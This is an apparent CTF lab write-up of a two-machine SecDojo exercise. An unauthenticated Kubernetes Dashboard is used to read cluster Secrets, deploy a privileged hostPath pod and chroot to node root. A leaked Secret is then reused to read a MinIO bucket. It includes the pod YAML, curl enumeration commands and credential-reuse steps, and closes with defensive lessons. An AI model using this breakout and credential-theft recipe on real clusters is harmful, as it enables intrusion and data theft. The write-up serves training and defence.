# Lab Bolivia — Kubernetes Dashboard + MinIO Credential Reuse

Write-up from a two-machine SecDojo lab (`la paz` + `santa cruz`), no companion brief or question list — pure recon-driven CTF stage. Kept here for revision and competition prep.

> **Safety and sharing note:** This write-up intentionally excludes the live MinIO credential and the final flag values, consistent with the rest of this repo. Treat any lab token, password, or flag as a secret and rotate/revoke it after the session.

## Lab objective

Two independently-named machines, 125 points total (75 + 50), goal simply "get root on each box." No vulnerable web app this time — both targets are **cloud infrastructure misconfigurations**:

- `la paz` (176.16.201.25) — a k3s (lightweight Kubernetes) node
- `santa cruz` (176.16.201.24) — a MinIO (S3-compatible) object storage node

## Recon map

| Target | Port | Service | Notes |
| --- | --- | --- | --- |
| la paz | 22 | SSH | Not the entry point |
| la paz | 80/443 | Traefik ingress | Default cert, low priority |
| la paz | 6443 | Kubernetes API server | `401 Unauthorized` on bare requests |
| la paz | 10250 | Kubelet API | `Unauthorized` — anonymous kubelet access disabled |
| la paz | **30000** | **Kubernetes Dashboard** | Loaded real HTML unauthenticated — the key finding |
| la paz | 30786, 30994 | Unlabeled NodePorts | Go-style `404`, dead ends |
| santa cruz | 22 | SSH (OpenSSH 8.9p1 Ubuntu) | Not used |
| santa cruz | **9000** | MinIO S3 API | |
| santa cruz | **9001** | MinIO Console | |

## Answers and reasoning

| Step | Finding | Evidence |
| --- | --- | --- |
| 1 | Dashboard backend answers with no auth | `GET /api/v1/login/status` → `"tokenPresent": false`, still returns valid data |
| 2 | Cluster-wide read access confirmed | `GET /api/v1/namespace`, `/api/v1/pod`, `/api/v1/secret` all return full real data, including `kube-system` |
| 3 | `local-path-provisioner` pod has no hostPath mount | Its `volumeMounts` only show a ConfigMap + its own SA token — ruled out as the direct privesc shortcut |
| 4 | Dashboard can also **create**, not just read | Confirmed by successfully deploying a custom pod via "Create from input" |
| 5 | `kube-system` namespace is deploy-restricted to the selected dropdown | "Cannot deploy to the namespace different than the currently selected one" — fixed by dropping the `namespace:` field |
| 6 | Privileged + hostPath pod → root on node | `chroot /host /bin/sh` inside the exec'd container returns real node root |
| 7 | `s3-credentials` Secret (namespace `default`, on la paz) is the real MinIO key pair | Pulled via `GET /api/v1/secret/default/s3-credentials`, base64-decoded |
| 8 | Default MinIO creds (`minioadmin:minioadmin`) do not work | `aws s3 ls` → `InvalidAccessKeyId` (clean rejection, not a connection error) |
| 9 | Reused la paz's leaked Secret as MinIO access/secret key | `aws --endpoint-url http://176.16.201.24:9000 s3 ls` succeeds, lists `my-bucket` |
| 10 | Bucket holds the flag directly, no shell needed on santa cruz | `my-bucket/proof.txt` → flag |

## Identity / attack chain

```text
Kubernetes Dashboard (port 30000, la paz)
  -> no auth required (tokenPresent: false)
  -> read: namespaces, pods, secrets (cluster-wide)
  -> create: arbitrary Pod via "Create from input"
  -> privileged Pod + hostPath mount of "/"
  -> exec into pod -> chroot /host -> root on la paz node

s3-credentials Secret (namespace default, read via same dashboard API)
  -> base64-decoded username/password
  -> reused as MinIO access key / secret key
  -> aws s3 (S3-compatible API) against santa cruz:9000
  -> my-bucket/proof.txt -> flag (no shell on santa cruz required)
```

The two machines were **not actually independent** — a Secret exposed through la paz's leaky dashboard directly unlocked santa cruz. This is the core lesson of the lab: check what's inside any Secret you can read before assuming you need a brand-new exploit for the next box.

## Step-by-step commands

### la paz — dashboard recon + root

```bash
# Full port scan
nmap -sV -sC -p- -T4 176.16.201.25

# Confirm anonymous dashboard access
curl -sk http://176.16.201.25:30000/api/v1/login/status

# Enumerate what anonymous access can see
curl -sk http://176.16.201.25:30000/api/v1/namespace
curl -sk http://176.16.201.25:30000/api/v1/pod
curl -sk http://176.16.201.25:30000/api/v1/secret

# (ruled out) inspect local-path-provisioner for a hostPath mount
curl -sk "http://176.16.201.25:30000/api/v1/pod/kube-system/local-path-provisioner-<hash>"
```

Deploy via dashboard UI → **+ CREATE → Create from input** (drop any explicit `namespace:` field — it must match the UI's selected namespace dropdown or the deploy is rejected):

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: hostpwn
spec:
  hostPID: true
  containers:
  - name: hostpwn
    image: rancher/local-path-provisioner:v0.0.31   # already cached on the node -> starts instantly
    command: ["sleep", "999999"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: hostroot
      mountPath: /host
  volumes:
  - name: hostroot
    hostPath:
      path: /
      type: Directory
```

Then, once the pod shows **Running** (Workloads → Pods → `⋮` → **Exec into pod**):

```sh
chroot /host /bin/sh
whoami
hostname
cat /root/*.txt 2>/dev/null
find / -iname "*flag*" -not -path "/proc/*" 2>/dev/null
```

**Flag (la paz / root — 75 pts):** captured and submitted — value redacted here (see safety note above)

### santa cruz — MinIO via leaked credentials

```bash
# Full port scan
nmap -sV -sC -p- -T4 176.16.201.24

# Default creds (fails cleanly - InvalidAccessKeyId)
aws configure set aws_access_key_id minioadmin
aws configure set aws_secret_access_key minioadmin
aws --endpoint-url http://176.16.201.24:9000 s3 ls

# Pull the real credentials from la paz's dashboard API
curl -sk "http://176.16.201.25:30000/api/v1/secret/default/s3-credentials"
# -> data.username / data.password, both base64

echo "<base64-username>" | base64 -d   # decodes to the real MinIO access key
echo "<base64-password>" | base64 -d   # decodes to the real MinIO secret key (not reproduced here)

# Reconfigure AWS CLI with the real key pair (values redacted — see note above)
aws configure set aws_access_key_id <decoded-access-key>
aws configure set aws_secret_access_key <decoded-secret-key>
aws --endpoint-url http://176.16.201.24:9000 s3 ls
# -> my-bucket

aws --endpoint-url http://176.16.201.24:9000 s3 ls s3://my-bucket --recursive
# -> proof.txt (42 bytes)

aws --endpoint-url http://176.16.201.24:9000 s3 cp s3://my-bucket/proof.txt ./
cat proof.txt
```

**Flag (santa cruz / root — 50 pts):** captured and submitted — value redacted here (see safety note above)

## Tooling notes

- Kali's built-in `mc` is **Midnight Commander** (a terminal file manager), not MinIO's client — it silently shadows the real `mc` binary name. Rather than fight the collision, used the **AWS CLI** (`aws`, pre-installed, with `boto3` available) against MinIO's S3-compatible API — works identically to real AWS S3 with `--endpoint-url`.
- The dashboard's "Create from input" validates the YAML's `namespace:` against whichever namespace is currently selected in the UI dropdown — not against RBAC. Dropping the field (deploying to whatever's selected) is simpler than syncing the two.

## Security lessons

- **Never expose the Kubernetes Dashboard without authentication.** `tokenPresent: false` returning real data is equivalent to handing out a cluster-admin-scoped read (and in this case, write) token to anyone who can reach the NodePort.
- **A Secret's blast radius isn't bounded by the cluster it lives in.** `s3-credentials` had nothing to do with Kubernetes' own operation — it was a real-world credential for an entirely separate host. Treat every Secret as a potential pivot point to other infrastructure, not just an in-cluster object.
- **Privileged pods + hostPath mounts of `/` are a complete container-to-host breakout**, not a partial one. Any identity that can create Pods in a cluster without PodSecurity admission controls enforced should be treated as equivalent to root on every node.
- **Don't assume default credentials and give up on a clean rejection.** `InvalidAccessKeyId` (vs. a connection error or timeout) confirms the service is healthy and reachable — the next step is finding the *real* key, not abandoning the target.
- **Enforce Pod Security Standards / admission control** (`restricted` profile) in any cluster reachable from untrusted networks, specifically to block `privileged: true` and arbitrary `hostPath` volumes.

## Interview summary

> "An unauthenticated Kubernetes Dashboard backend on `la paz` gave full cluster read access and the ability to create pods. I deployed a privileged pod with a hostPath mount of `/`, exec'd in, and chrooted out to root on the node. Along the way, the same dashboard leaked a Secret (`s3-credentials`) that turned out to be the real access/secret key pair for a completely separate machine, `santa cruz`, running MinIO. Reusing that credential against MinIO's S3 API gave direct read access to a bucket containing the second flag — no shell on that box was ever needed. The fix in both cases is the same principle: never expose a cluster management surface without auth, and treat every readable Secret as a potential credential for something outside the cluster too."

---

*Flags submitted: 2/2 · Points: 125/125*
